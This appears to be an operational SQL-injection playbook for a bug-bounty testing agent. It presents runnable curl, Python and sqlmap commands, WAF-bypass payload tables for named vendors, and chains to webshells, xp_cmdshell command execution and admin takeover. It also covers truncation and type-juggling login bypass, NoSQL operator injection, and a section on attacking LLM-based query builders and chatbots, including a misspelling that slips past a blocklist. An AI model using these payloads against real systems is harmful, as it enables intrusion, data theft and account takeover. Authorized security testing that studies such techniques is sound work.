Treat the ORM as a thin wrapper: raw fragments slip through. Audit `whereRaw`/`orderByRaw`,
string interpolation into LIKE/IN/ORDER, identifier quoting when user input becomes a table
or column name, JSON containment operators exposed with raw fragments, and partial
parameterization where operators or lists stay unbound.

```bash
T=https://target.example
# ORDER BY: no UNION possible; boolean through CASE, error through division
for p in "1 CASE WHEN 1=1 THEN name ELSE id END" "1 CASE WHEN 1=2 THEN name ELSE id END" \
         "(CASE WHEN 1=2 THEN 1 ELSE 1/0 END)"; do
  curl -sS -o /tmp/o.out -w "$p -> status=%{http_code} len=%{size_download}\n" --get \
    --data-urlencode "sort=$p" "$T/api/items"
done
```

```bash
# identifier position: break out of the quoted identifier, then subquery
curl -sS -o /tmp/i.out -w "status=%{http_code} len=%{size_download}\n" --get \
  --data-urlencode "field=name,(SELECT 1)" "$T/api/items"
# JSON leaf and JSONB operator surfaces
curl -sS -o /tmp/j.out -w "status=%{http_code}\n" --get \
  --data-urlencode 'data={"acctid":"1 AND 1=2"}' "$T/api/items"
curl -sS -o /tmp/k.out -w "status=%{http_code}\n" --get \
  --data-urlencode 'where=name:{"$ne":"x"}' "$T/api/items"
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
# ORM filter DSL: sanitizer passes unknown keys through, builder joins a relation
for p in ("updatedBy.resetPasswordToken.startsWith=",
          "updatedBy.resetPasswordToken.$startsWith=",
          "where[updatedBy][resetPasswordToken][$startsWith]=a"):
    d = probe(None, base="https://target.example/api/articles?" + p)
    print(p, fmt(d))
PY
```

```bash
# PDO emulated prepares: a null byte plus ? in an identifier position injects a placeholder
curl -sS -o /tmp/pdo.out -w "status=%{http_code}\n" \
  "https://target.example/list?name=x&col=?%00"
# read the error: HY093 means you injected a placeholder, 1064 means you are in the SQL
grep -oE 'HY093|1064|SQLSTATE\[[A-Z0-9]+\]' /tmp/pdo.out | head
```

Uncommon contexts, each its own oracle:
- ORDER BY/GROUP BY/HAVING: `CASE WHEN (condition) THEN col1 ELSE col2 END` for a boolean channel, `(SELECT CASE WHEN (cond) THEN 1/0 ELSE 1 END)` for error-based.
- LIMIT/OFFSET: inject into OFFSET to change page shape, or gate a delay in a subquery.
- Full-text/search helpers: `MATCH AGAINST`, `to_tsvector`/`to_tsquery` with payload mixing.
- XML/JSON functions: malformed documents or paths generate errors that carry parser detail.
- Stored procedures and functions: `EXEC sp_name '<input>'` or `SELECT func('<input>')`, which often build internal SQL even when the calling query is bound.

## Test 11: Length and grammar constraints

A rejection at a length threshold is a filter, not a dead payload. Measure the accepted
length, compress the payload, then design extraction around the remaining budget.

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
base = probe("1")["sha"]
def accepted(p):
    return probe(p)["sha"] == base
# binary search the byte budget on a value that is semantically identical to 1
lo, hi = 1, 4096
while lo < hi:
    mid = (lo + hi + 1) // 2
    if accepted("1" + " " * mid + "AND 1=1"):
        lo = mid
    else:
        hi = mid - 1
print("accepted padding bytes:", lo, "budget around:", lo + len("1AND 1=1"))
PY
```

```bash
T=https://target.example
# compressed boolean under a character budget: no SELECT, no spaces, shortest forms
for p in "'AND(CASE WHEN(1=1)THEN 1ELSE 1/0END)=1OR'1'='1" \
         "'AND(CASE WHEN(1=2)THEN 1ELSE 1/0END)=1OR'1'='1"; do
  curl -sS -o /tmp/l.out -w "len=${#p} status=%{http_code}\n" --get \
    --data-urlencode "id=$p" "$T/api/items"
done
```

Compression moves, in the order they pay: drop `SELECT` and `FROM DUAL` where legal, drop
spaces (`CASE WHEN(1=1)THEN 1ELSE 1/0END`), use `1` where `NULL` is not needed, address
rows with `OFFSET n ROWS FETCH NEXT 1 ROWS ONLY` only while it fits, and when it does not,
enumerate with `COUNT(*) ... WHERE table_name LIKE 'SYS_______'`. Guess identifier names
from a real wordlist when the budget forbids dumping the schema.

## Test 12: Filter and WAF bypass

Encoding and comment tricks first, then structural moves. Every variant is sent with the
same oracle so the comparison stays honest.

| WAF/filter | Bypass technique | Example payload |
|---|---|---|
| ModSecurity CRS | Comment-wrapped keywords plus case randomization | `/*!50000UniOn*/ /*!50000SeLeCt*/ 1,2,@@version` |
| Cloudflare | Chunked Transfer-Encoding splits the payload across chunks | `Transfer-Encoding: chunked` with the split at a keyword boundary |
| AWS WAF | HTTP parameter pollution, duplicate param with a split payload | `?id=1&id=' UNION SELECT 1,2,3--` when the backend joins them |
| Akamai | Scientific notation in numeric context, inline comments | `1e0 UNION SELECT 1,2,3` or `1 /*!UNION*/ /*!SELECT*/ 1,2,3` |
| Imperva/Incapsula | Unicode normalization plus double URL encoding | `%2527 UNION%2520SELECT%25201,2,3` |
| Regex `UNION\s+SELECT` | Replace whitespace with a comment | `UNION/**/SELECT`, `UNION%0aSELECT`, `UNION%09SELECT` |
| `SLEEP\(` blocked | XOR/IF wrapper, `BENCHMARK` fallback | `'XOR(if(now()=sysdate(),sleep(5),0))OR'` |
| Quote blocked | Hex literals, `CHAR()` | `UNION SELECT CHAR(97,100,109,105,110)` or `0x61646d696e` |
| `AND`/`OR` blocked | Symbolic operators, double pipe | `1 && 1=1`, `1 \|\| 1=1`, `1 XOR 0` |
| `--` comment blocked | Alternative terminators | `#`, `/*`, `;%00`, `' AND '1'='1` (balanced quotes, no comment) |
| Input length under 50 | Stacked short queries, `OR 1=1` | `' OR 1=1#` (11 chars), `1;SELECT 1#` |

| Blocked | Bypass | Notes |
|---|---|---|
| Space | `/**/`, `%09`, `%0a`, `%0b`, `%0c`, `%0d`, `+`, `%a0` | Inline comments are the most reliable; `+` works in a URL query |
| Single quote | Hex literals `0x`, `CHAR()`, backslash `\'`, double encoding `%2527` | Hex for comparisons: `WHERE name=0x61646d696e` |
| Double quote | Backtick (MySQL identifier), `%2522`, `CHAR(34)` | MySQL accepts a backtick as an identifier quote |
| `UNION` | `UNiOn`, `UN/**/ION`, `/*!50000UNION*/`, subquery in `WHERE` | If every UNION form is blocked, switch to error or blind |
| `SELECT` | `SeLeCt`, `SE/**/LECT`, `/*!SELECT*/`, hex of the needed data | Combine with case randomization |
| `AND`/`OR` | `&&`/`\|\|`, `XOR`, `BETWEEN`, `IN`, `LIKE`, `RLIKE` | `1 && (SELECT...)` is `1 AND (SELECT...)` |
| `=` | `LIKE`, `RLIKE`, `REGEXP`, `IN()`, `BETWEEN x AND x`, negated `<>` | `WHERE user LIKE 'admin'` replaces `WHERE user='admin'` |
| Comment `--` | `#`, `;%00`, balanced quotes `' AND '1'='1`, `/*` | `%23` for `#` in a URL |
| `INFORMATION_SCHEMA` | Case change, short aliases, MySQL dot syntax | Or skip it: brute column names against a known table |
| Comma | `UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b` | JOIN-based column separation avoids commas |

Bypass primitives worth keeping in one list: `/**/` and `/**/!00000` comments, the
ideographic space bytes `0xe3 0x80 0x80`, keyword splitting (`UN/**/ION`, `U%4eION`),
backticks and quote variants, case folding, scientific notation and signed/hex numerics
(`0x61646d696e`), `char()`/`CONCAT_WS` token building, double URL encoding and Unicode
normalization (NFKC/NFD), and clause relocation through subselects, derived tables, CTEs
(`WITH`) and lateral joins.

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
base = probe("1")
variants = [
    "1 AND 1=1", "1%20AND%201=1", "1/**/AND/**/1=1", "1%09AND%091=1",
    "1%0aAND%0a1=1", "1+AND+1=1", "1 AND/**/1=1", "1 AnD 1=1",
]
for v in variants:
    d = probe(None, base="https://target.example/api/items?id=" + v)
    print("%-22s %s delta_len=%d" % (v, fmt(d), d["len"] - base["len"]))
PY
```

## Test 13: LLM-mediated query builders and AI surfaces

When the backend is a model translating natural language into a query, the same payload is
sometimes accepted, sometimes errored, sometimes delayed. Non-determinism is not a defence:
it is a judgement layer you can argue with. Send the identical request ten times before
modelling anything as timing.

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
# determinism check: variability across identical sends means a judgement layer
seen = {}
for _ in range(10):
    d = probe("1'")
    seen.setdefault((d["status"], d["len"], d["sha"]), 0)
    seen[(d["status"], d["len"], d["sha"])] += 1
print("distinct response classes across 10 identical sends:", len(seen))
for k, v in seen.items():
    print(v, k)
PY
```

```bash
T=https://target.example
# deterministic boolean oracle from two values the backend already accepts
for p in "if(substr((SELECT WorkOrderNumber FROM t),1,1)='W','WO20230103','WO20230101')" \
         "if(substr((SELECT WorkOrderNumber FROM t),1,1)='Z','WO20230103','WO20230101')"; do
  curl -sS -o /tmp/ai.out -w "status=%{http_code} len=%{size_download}\n" -X POST "$T/api/history" \
    -H 'Content-Type: application/json' -d "{\"q\":\"$p\"}"
done
# a deliberately long payload discloses the query shape and a real column and prefix
```

```bash
# blocklist bypass through the correcting layer: misspell a blocked token
curl -sS -o /tmp/ai2.out -w "status=%{http_code}\n" -X POST "$T/api/history" \
  -H 'Content-Type: application/json' \
  -d '{"q":"select table_name from information.schema.schemata"}'
```

Rules for this surface: find two known-valid values and make both oracle branches return
valid results; treat `sqlmap` reporting "vulnerable but no data" as a channel problem; test
whether a chatbot has SQL or shell tool access by asking a question whose answer you can
verify independently (row count, `CURRENT_USER`), then confirm it executed your query rather
than hallucinating.

## Tooling: sqlmap, Burp and the in-image fallbacks

`sqlmap` is an optional convenience, not the procedure. The shipped image carries it for
ad-hoc manual use and an operator may install a newer release, but every step above runs on
`curl` and `python3` from the image, and the platform has request capture, the OOB
collaborator and its own extraction log. If the binary is absent (slim image, restricted
sandbox, operator uninstall) run the harness blocks; absence of sqlmap is never a reason to
mark a probe blocked.

```bash
# a request file is the portable input: save a raw request from the capture, then point sqlmap at it
# traffic_search(host="target.example", contains="api/items"); traffic_get(id="<row id>")
printf 'GET /api/items?id=1 HTTP/1.1\r\nHost: target.example\r\nConnection: close\r\n\r\n' > /tmp/req.txt
sqlmap -r /tmp/req.txt -p id --batch --level=5 --risk=3 --technique=BEUSTQ --threads=4 \
  --output-dir=/tmp/sqlmap
# header-only injection needs the header named as the parameter
sqlmap -r /tmp/req.txt -p "X-Forwarded-For" --batch --level=5
# metadata before enumeration
sqlmap -r /tmp/req.txt -p id --batch --current-user --current-db -b
# one table, bounded, to prove data access without dumping the estate
sqlmap -r /tmp/req.txt -p id --batch -D app -T users --columns --dump --where="id=1"
```

Reading a sqlmap result:
- "vulnerable" with no data means the channel is wrong for that filter, not that the parameter is clean; rebuild a deterministic oracle by hand.
- A `--technique` that fails while another succeeds localizes the filter (UNION blocked but boolean open, for example).
- Never let the scanner define the evidence: its payloads are invisible to the report, so re-run the winning payload with curl and capture it.
- A scanner never sees second-order or an LLM-mediated backend; do not use "sqlmap clean" as a negative for those.

Burp Intruder and Turbo Intruder are operator-install conveniences for the character-by-character loops. The in-image fallback is `bisect_char` above: about seven requests per character instead of 95, and a log line per position that the report can quote.

## Validation

1. Show a reliable oracle (error, boolean, time or OAST) and prove control by toggling predicates; both branches must differ deterministically across repeats.
2. Extract verifiable metadata (version, current user, database name) through the established channel, and confirm a reconstructed value with one full-equality payload.
3. Retrieve or modify a non-trivial target (table rows, role flag) inside legal scope, never another tenant's bulk data.
4. Provide reproducible requests that differ only in the injected fragment, with the baseline in the same capture.
5. Where applicable, demonstrate defense-in-depth bypass: WAF on, a variant still works, and the winning variant is captured.
6. For a second channel, prefer an independent confirmation (boolean plus time, or in-band plus OOB) over repeating the same payload.

## False positives

- Generic errors unrelated to SQL parsing or constraints; a 500 on a malformed request is not injection.
- Static response sizes from templating rather than predicate truth; a differing banner or timestamp is not a boolean channel.
- Artificial delays from network, CPU, cache misses or a WAF tarpit that are unrelated to the injected function call.
- Parameterized queries with no string concatenation, verified by code review; a reflected quote plus a clean database error is a parameterized query working.
- A `1/0` gadget that returns the same error for both branches is not an oracle; the discriminator must differ.
- A value that renders but only appears in a client-side template or a search engine response is a rendering or NoSQL issue, not SQL execution.
- Non-determinism read as timing when the backend is a model or a load-balanced pool of versions.
- Your own row or your own account returned: not an injection finding until the query crosses a permission boundary.
- `ROWNUM=2` or `SUBSTR` past end returning nothing, read as "the table has no rows"; that is row addressing and NULL semantics.

A leaked database parser error is the opposite of a false positive: it is confirmation. Only
when the benign value errors identically is the request shape at fault.

## Chain to impact

End impact is always one of: data exfiltration with privacy or regulatory exposure;
authentication and authorization bypass through manipulated predicates; server-side file
access or command execution where the platform and privilege allow it; or persistent
supply-chain impact through modified data, jobs or procedures. Chain to the end of that
list before filing, not to the first signal.

| Chain | Steps | Severity shape |
|---|---|---|
| SQLi to RCE | `INTO OUTFILE` webshell, or `xp_cmdshell`/`COPY FROM PROGRAM` executes OS commands | Critical |
| SQLi to admin takeover | Login bypass with `' OR 1=1 --`, or extract a password hash and crack it | Critical |
| Blind SQLi to account takeover | Time or boolean extraction of password hashes or OAuth tokens, then impersonation | High to critical |
| Second-order SQLi to stored XSS | Payload stored in a database field, rendered unescaped in an admin dashboard | High |
| SQLi to source disclosure | `LOAD_FILE('/var/www/config.php')` leaks database credentials and API keys | Critical |
| SQLi in search to export to PII breach | `UNION SELECT email,password FROM users` in a search result that exports to CSV or PDF | High to critical |
| Header SQLi to log poisoning | `Referer` carries a PHP payload written by the log INSERT, then the log is served as PHP | Critical |
| Nested SQLi to SSRF | Query output controls a server-side URL fetch (image or PDF generator) and pivots into an internal API | Critical |

Corpus examples of the chain reaching data: `synack-029` dumps the database name, user and a
table one character at a time through a compressed boolean gadget; `synack-058` extracts
`USER`, schema and session context through a DECODE type-resolution oracle; `synack-051`
extracts table, column and values through a subquery error gadget in PostgreSQL ORDER BY;
`vendor-015` turns an ORM filter into a prefix oracle on an administrator reset token and
finishes in admin account takeover; `synack-032` reaches `postgres` through a chatbot and
dumps a person table; `vendor-027` carries a subquery into an identifier position and lists
`information_schema`.

## Evidence bar

The recorder's minimum for an injection finding: confirmed output or side effect, and a
blind channel needs a time or boolean channel plus data. Out-of-band SQLi is quarantined
without a recorded callback. What that means in captures:

- The untouched baseline and the injected request, pasted raw, differing only in the fragment; the same pair for the false branch.
- Oracle calibration: status, length, body hash, ETag and median milliseconds over at least three samples per branch, with the repeat count stated.
- Engine fingerprint: the positive and negative probe matrix, at least two independent signals, before any extraction claim.
- Extraction log with a per-position line (payload, position, candidate, response class) and one full-equality confirmation of the reconstructed value.
- Second-order: both requests, the stored sentinel, and the trigger response, in order and timestamped.
- Out-of-band: the full 32-hex token from `oob_create`, then the hit fields (`id`, `proto`, `remote_addr`, `host`, `path` or `headers`, `received_at`); a token that never fired is a fact, not evidence.
- A duplicate-safe chain statement: what the injected query reaches (database, table, principal) and what the attacker gains, not the intermediate signal.
- Negatives go to `record_fact` with the matrix, the payloads sent and `confidence` marked `inferred` unless the means were exhausted.

Rejected as evidence: one quote producing one error, `sqlmap` output with no captured payload,
a delay measured once, your owns row returned, `FROM DUAL` alone, a payload accepted but
never executed, and any extraction that cannot be reproduced from the capture.

## Platform execution path

1. `chain-building` with `vulnclass="sql-injection"` for the chain skeleton and proof bar before spending the round.
2. `program_intel` with `action="scope"` (platform plus handle) to confirm the host and parameter are in scope and the class is payable; `action="detail"` for the payout table when severity is contested.
3. `traffic_search` with `host`, `contains` and `body_contains` to find the request that reached the sink; `traffic_get` with the row `id` for the raw pair. Reuse before re-sending.
4. `obsidra_test_account` with `action="plan"` then `action="register"` when the sink is authenticated; two identities so extraction proves another principal's data rather than your own.
5. `oob_create` with a `purpose` naming the sink and a short `ttl_minutes` for every blind or OOB probe; read `configured` first, embed `url` or `token.host_hint`, then `oob_hits` with `token`, `after_id` and `wait_seconds` (60 is usually enough) until the hit arrives or the budget is spent.
6. `record_fact` per verdict, one summarising fact per exploration: `summary` is the conclusion, `detail` carries the matrix row and payloads, `evidence` is the one line with the observed response, `confidence` is `observed` or `inferred`.
7. `report_finding` with `vulnclass`, a `name` that is a title (class plus endpoint/parameter, 96 characters), `severity`, `summary`, `evidence` (the calibration and extraction log), `description` (root cause), `impact` (the data reached) and `remediation`.
8. `bind_finding_traffic` with the standalone `finding_id` returned by `report_finding` and `traffic_refs` roles `baseline`, `proof`, `verification` or `supporting`; then `get_finding_traffic` and `update_finding_report` with the version actually read.
9. `honeypot_check` before a long extraction on an unfamiliar host; `prove_goal` or `goal_met` only when the chain reaches data, not when an oracle works.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-029` | A hard payload-length filter is a tuning problem, not a dead parameter; compressed `CASE WHEN ... 1/0` boolean gadgets; Oracle `OFFSET/FETCH` and `COUNT(*) LIKE` enumeration; length threshold measured by binary search. |
| `synack-051` | Injection inside ORDER BY: boolean, UNION and time all fail; the PostgreSQL planner validates both CASE branches, so the error gadget must sit in a scalar subquery in the unreached branch; operator-context fuzzing and engine fingerprint by function success. |
| `synack-058` | Oracle DECODE type resolution gives a 200/500 oracle only when the false branch is genuinely non-numeric; quote parity first; full-value confirmation defeats the NULL-padding trap; `FROM DUAL` alone is not proof of Oracle. |
| `synack-033` | LLM-mediated query builder: non-determinism is a judgement layer, not timing; a boolean oracle built from two known-valid values; a misspelling that the correcting layer rewrites past a blocklist. |
| `synack-032` | An AI feature with SQL tool access and no real authentication is a query interface; verify execution with `CURRENT_USER` and row counts before trusting the model. |
| `vendor-015` | "Sanitize the known keys then spread the rest" hands unknown filter operators to the ORM; an operator on a token prefix becomes a character-at-a-time oracle, then account takeover. |
| `vendor-027` | Emulated prepared statements: a null byte plus `?` in an identifier position creates the injection point; HY093 means a placeholder was injected, 1064 means SQL was reached. |
| `synack-014` | Server-evaluated filter languages (`$filter`) are injection surfaces when the grammar is not allowlisted; dropping clauses and substituting operators widens the result set. |
| `synack-041` | A datastore HTTP port can be an evaluator: reflected tokens and engine-specific errors mean the query string is interpreted, and the language's OS primitive is the impact. |

## Pro tips

1. Pick the quietest reliable oracle first; avoid noisy long sleeps.
2. Normalize responses (length, ETag, digest) to reduce variance when diffing.
3. Aim for metadata, then jump directly to business-critical tables; minimize lateral noise.
4. When UNION fails, switch to error or blind bit extraction; prefer OAST when available.
5. Treat ORMs as thin wrappers: raw fragments slip through, so audit `whereRaw`/`orderByRaw`.
6. Use CTEs and derived tables to smuggle expressions when a filter blocks SELECT directly.
7. Exploit JSON/JSONB operators in PostgreSQL and JSON functions in MySQL for side channels.
8. Keep payloads portable; maintain per-DBMS dictionaries for functions and types.
9. Validate mitigations with negative tests and code review: parameterize operators and lists, not only values.
10. Document exact query shapes; a defense must match how the query is constructed, not how it is assumed to be built.
11. Test GraphQL `query` and `mutation` arguments: variables in resolvers hit raw SQL, especially custom filters, sort arguments and `where` clauses in hand-rolled resolvers.
12. Fuzz bulk and batch endpoints (CSV import, bulk update, multi-row INSERT): each cell is an injection point, and devs parameterize the first row then `implode()` the rest.
13. Inject into headers that are logged to the database: `X-Forwarded-For`, `Referer`, `User-Agent`, `Accept-Language`; use the level-5 header targeting in sqlmap or an explicit `-p` header name.
14. ORDER BY differs from WHERE: no UNION, so use `CASE WHEN (condition) THEN col1 ELSE col2 END` for a boolean channel or `(SELECT CASE WHEN ... THEN 1/0 ELSE 1 END)` for error-based.
15. Optimize time-based blind with binary search (about 7 requests per character) or conditional errors instead of `SLEEP`; `(SELECT CASE WHEN (cond) THEN 1/0 ELSE 1 END)` returns instantly and avoids rate-limit triggers.
16. Test stored procedures and functions: `EXEC sp_name '<input>'` or `SELECT func('<input>')` often build internal SQL even when the calling query is parameterized.
17. For every acquired company in a program scope, enumerate the original company's infrastructure; acquired domains keep legacy stacks with unpatched SQLi.
18. WordPress pipeline: enumerate `wp_ajax_nopriv_*` actions, trace each handler to its queries, and grep for unprepared `$wpdb->query()` calls.
19. Filter passthrough endpoints with field-restricted output are blind-injection oracles: any endpoint accepting a structured query (MongoDB, Solr, a custom DSL) with limited output is a blind channel.
20. Legacy PHP integer-parameter sweep: fingerprint `X-Powered-By: PHP/<version>`, find numeric URL parameters, and use `0'XOR(if(now()=sysdate(),sleep(N),0))XOR'Z` as a universal MySQL probe.

## Truncation and type juggling

Boundary behaviour that turns into auth bypass without a classic quote payload:

- SQL truncation: MySQL silently truncates `VARCHAR(N)` values beyond N characters. Register `admin` followed by spaces and one extra character; it is stored as `admin` after truncation, and the login query matches the real admin row. Works when INSERT truncates but SELECT uses an exact match on the truncated value.
- PHP and MySQL type juggling: `0 == "any_string"` is true in PHP loose comparison. If the password check uses `==` instead of `===` after a fetch, password `0` matches any non-numeric stored hash. Likewise `WHERE id = '0admin'` casts `'0admin'` to `0`, matching `id=0`.
- Implicit casting: MySQL `WHERE varchar_col = 0` matches every row whose column starts with a non-numeric character. Inject the numeric `0` where a string is expected to bypass filters that expect quotes.

## NoSQL injection crossover

When a target uses both SQL and NoSQL stores, test both surfaces. The string-typed params
carry the SQL tests above; the object-typed params carry these.

| Target | Operator injection | Example payload |
|---|---|---|
| MongoDB (Meteor/Express) | `$ne`, `$gt`, `$regex`, `$where`, `$or` as object keys | `{"username":{"$ne":""},"password":{"$ne":""}}` |
| MongoDB `$where` | JavaScript execution in the predicate | `$where: "this.password.match(/^a/) && sleep(5000)"` |
| MongoDB `$regex` | Wildcard match bypassing exact-match auth | `{"username":"admin","password":{"$regex":".*"}}` |
| Elasticsearch | Query DSL injection through `_search` | `{"query":{"match":{"field":"*"}}}` or scripting |
| Redis (Lua eval) | `EVAL` with a user-controlled body | `EVAL "redis.call('keys','*')" 0` |

Cross-surface signal: if the app has both `/api/search` (Elasticsearch) and `/api/users`
(SQL), test both. Object-typed params (`param[key]=val`, a JSON object where a string is
expected) trigger NoSQL; string-typed params trigger SQL. Changing clauses and getting a 200
is not injection until the result set changes, and your own record is not the boundary.

## Summary

Modern SQLi succeeds where authorization and query construction drift from assumptions.
Bind parameters everywhere, avoid dynamic identifiers, and validate at the exact boundary
where user input meets SQL. The completion gate is the probe matrix with evidence; the
evidence bar is a calibrated oracle plus data, and the platform tools are how that evidence
becomes a finding instead of a transcript.
